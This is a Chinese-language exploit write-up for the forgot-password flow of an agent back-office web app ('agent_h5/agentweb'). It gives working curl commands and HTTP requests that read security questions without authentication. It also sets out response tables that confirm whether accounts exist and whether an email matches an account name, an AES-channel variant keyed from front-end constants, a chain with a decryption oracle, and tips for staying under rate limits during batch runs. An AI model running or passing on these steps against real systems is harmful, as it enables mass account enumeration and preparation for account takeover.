# 代理后台忘记密码链：未认证密保问题泄露 + 账号存在性/邮箱配对双 oracle

## 1. 前置条件

- 目标为 agent_h5 / agentweb 系代理后台（SPA + `/agent/api/v1`）。
- 需要两个**公开前端常量**（从 bundle 或浏览器请求头抄，不是凭据）：
  - `X-API-SITE`（示例站点族为 `9037`）
  - `X-Api-XXX`（前端硬编码的静态值；同时也是 AES 信道的 key）
- **无需登录态、无需 Cookie、无需 X-API-TOKEN**（接口定义 `needToken:false`）。
- 只需知道/猜测目标代理账号名。

## 2. 主漏洞：未认证读取密保问题明文

```http
POST /agent/api/v1/member/forgetPassWord/getSecurityQuestionNoLogin HTTP/1.1
Host: <HOST>
Content-Type: application/json;charset=UTF-8
X-API-SITE: 9037
X-Api-XXX: <前端硬编码静态值>

{"agentName":"<AGENT>"}
```

响应（成功）：

```json
{"data":{"question":"<明文密保问题>"},"message":"成功","status_code":6000}
```

curl 版：

```bash
curl -sS -X POST 'https://<HOST>/agent/api/v1/member/forgetPassWord/getSecurityQuestionNoLogin' \
  -H 'Content-Type: application/json;charset=UTF-8' \
  -H 'X-API-SITE: 9037' \
  -H 'X-Api-XXX: <前端硬编码静态值>' \
  -d '{"agentName":"<AGENT>"}'
```

判据：HTTP 200 + `status_code=6000` + `data.question` 非空 → 该代理账号存在，且密保问题**明文**泄露（无需任何前置校验、无需 token、无图形码、无邮件验证码）。

**要点（实测补充）**：同一账号连续调用会返回**不同的密保题目**（实测两次分别返回两题不同明文），即多题账号可被逐题枚举，为社工话术/答案字典准备素材。

## 3. 账号存在性 oracle（同一接口，第二文案）

对**不存在的** agentName 打同一接口：

```json
{"data":null,"message":"账号或验证信息错误","status_code":6008}
```

→ 6000 有题 vs 6008「账号或验证信息错误」= 账号是否存在。不需要猜邮箱即可完成存在性枚举。

## 4. 配对 oracle：账号名 + 注册邮箱是否匹配

```http
POST /agent/api/v1/member/forgetPassWord/checkInfo HTTP/1.1
Host: <HOST>
Content-Type: application/json;charset=UTF-8
X-API-SITE: 9037
X-Api-XXX: <前端硬编码静态值>

{"agentName":"<AGENT>","gmail":"<候选邮箱>","authCode":"","type":"2"}
```

**三态对照表（关键：6008 有两种不同文案）**：

| 场景 | 响应 | 判定 |
|---|---|---|
| 账号存在且邮箱配对正确 | `{"data":{},"message":"成功","status_code":6000}` | 配对成立（本步**不需要邮件验证码**） |
| 账号存在但邮箱不对 | `{"data":{},"message":"用户名或邮箱错误","status_code":6008}` | 账号存在，邮箱不匹配 |
| 账号名不存在 | `{"data":{},"message":"用户名错误，请重新输入","status_code":6008}` | 账号不存在 |

curl 版：

```bash
# 正确邮箱
curl -sS -X POST 'https://<HOST>/agent/api/v1/member/forgetPassWord/checkInfo' \
  -H 'Content-Type: application/json;charset=UTF-8' \
  -H 'X-API-SITE: 9037' -H 'X-Api-XXX: <前端硬编码静态值>' \
  -d '{"agentName":"<AGENT>","gmail":"<正确邮箱>","authCode":"","type":"2"}'

# 错误邮箱（阴性对照）
curl -sS -X POST 'https://<HOST>/agent/api/v1/member/forgetPassWord/checkInfo' \
  -H 'Content-Type: application/json;charset=UTF-8' \
  -H 'X-API-SITE: 9037' -H 'X-Api-XXX: <前端硬编码静态值>' \
  -d '{"agentName":"<AGENT>","gmail":"zzzz999@gmail.com","authCode":"","type":"2"}'

# 不存在的账号名（第三文案基线，先打这个再批量）
curl -sS -X POST 'https://<HOST>/agent/api/v1/member/forgetPassWord/checkInfo' \
  -H 'Content-Type: application/json;charset=UTF-8' \
  -H 'X-API-SITE: 9037' -H 'X-Api-XXX: <前端硬编码静态值>' \
  -d '{"agentName":"zz_no_such_agent9x","gmail":"zzzz999@gmail.com","authCode":"","type":"2"}'
```

判据：6000 = 账号名与邮箱字符串配对成立；6008 按文案分「存在但邮箱错」/「账号不存在」。`authCode` 传空串即可，服务端不校验。

## 5. AES 私密信道变体（明文入口被关时，本次 q2i7c4q1n6c9 实际用的形态）

```
路径 = /xxxx/ + base64(AES-256-CBC(ts_sec + "/agent/api/v1/member/forgetPassWord/getSecurityQuestionNoLogin"))
body = base64(AES-256-CBC(json))
头   = X-API-SITE: 9037 / X-API-CLIENT: agent_web / Content-Type: application/json
```

`key` 与明文 `X-Api-XXX` 头同值（可直接从请求头抄），`iv` 与 `X-API-SITE`/`X-API-CLIENT` 同在前端 bundle 中（bundle 里明文可见）。响应 body 亦为 AES 密文，解密后是同一 JSON（`status_code` / `message` / `data.question`）。

实测示例（已脱敏）：

```
POST /xxxx/<b64(AES(ts+"/agent/api/v1/member/forgetPassWord/getSecurityQuestionNoLogin"))>
body: b64(AES({"agentName":"<AGENT>"}))
→ {"data":{"question":"<明文问题 A>"},"message":"成功","status_code":6000}
   再调一次 → {"data":{"question":"<明文问题 B>"},"message":"成功","status_code":6000}
   不存在账号 → {"data":null,"message":"账号或验证信息错误","status_code":6008}
```

## 6. 与解密 oracle 串联

同产品族的 `/site/api/v1/site/common/singleDataDecryption` 是可回显明文的 AES-CBC 解密 oracle（无 MAC、无填充校验）。若只拿到邮箱句柄/密文而非明文邮箱，可用它还原成明文，再喂给第 4 步 `checkInfo` —— 找回密码链「账号+邮箱确认」可零成本通过，剩余只剩密保答案/改密环节。

## 7. 影响与定级

- 泄露内容：任意已知代理账号的**密保问题明文**（可多题枚举），是社工话术与密保答案字典的前置素材。
- 附带 oracle：账号存在性（两种接口各自独立）+ 账号↔注册邮箱归属关系，可批量，无频率限制时吞吐取决于目标限流。
- 不直接导致账号接管，单独定 medium/low；作为改密链前置情报，与解密 oracle / 弱口令 / 找回逻辑缺陷串联后价值上升。

## 8. 失败排查

| 现象 | 原因 |
|---|---|
| `6008 平台类型错误` 一类 | 缺 `X-API-SITE` 或 `X-Api-XXX` / 值不对 |
| 404、返回 SPA 外壳 | 明文 `/agent/api` 入口未开放，改走 `/xxxx/` AES 信道 |
| 405 / 空响应 | 用了 GET，必须 POST JSON |
| `question` 为空但 6000 | 该账号未设密保问题（存在性仍成立，可用 checkInfo 复核） |
| 6008 文案与本文不同 | 换站/换版本，先打不存在账号做基线，按实际文案重定判定表 |
| 连续请求后报错 | 触发限流，放慢到 ≥2–3s/请求 |
